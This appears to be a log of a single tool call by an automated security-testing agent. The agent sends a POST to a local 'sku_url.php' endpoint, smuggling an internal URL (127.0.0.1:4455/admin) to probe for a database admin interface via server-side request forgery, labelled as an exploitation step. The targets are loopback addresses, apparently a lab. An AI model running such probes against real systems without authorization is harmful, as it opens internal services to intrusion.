# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察是否返回数据库管理界面或配置信息","directly_call_identifier":"ssrf_internal_db_admin_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:4455/admin","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"id":"vuln_exploit","op":"doing"}]}
```

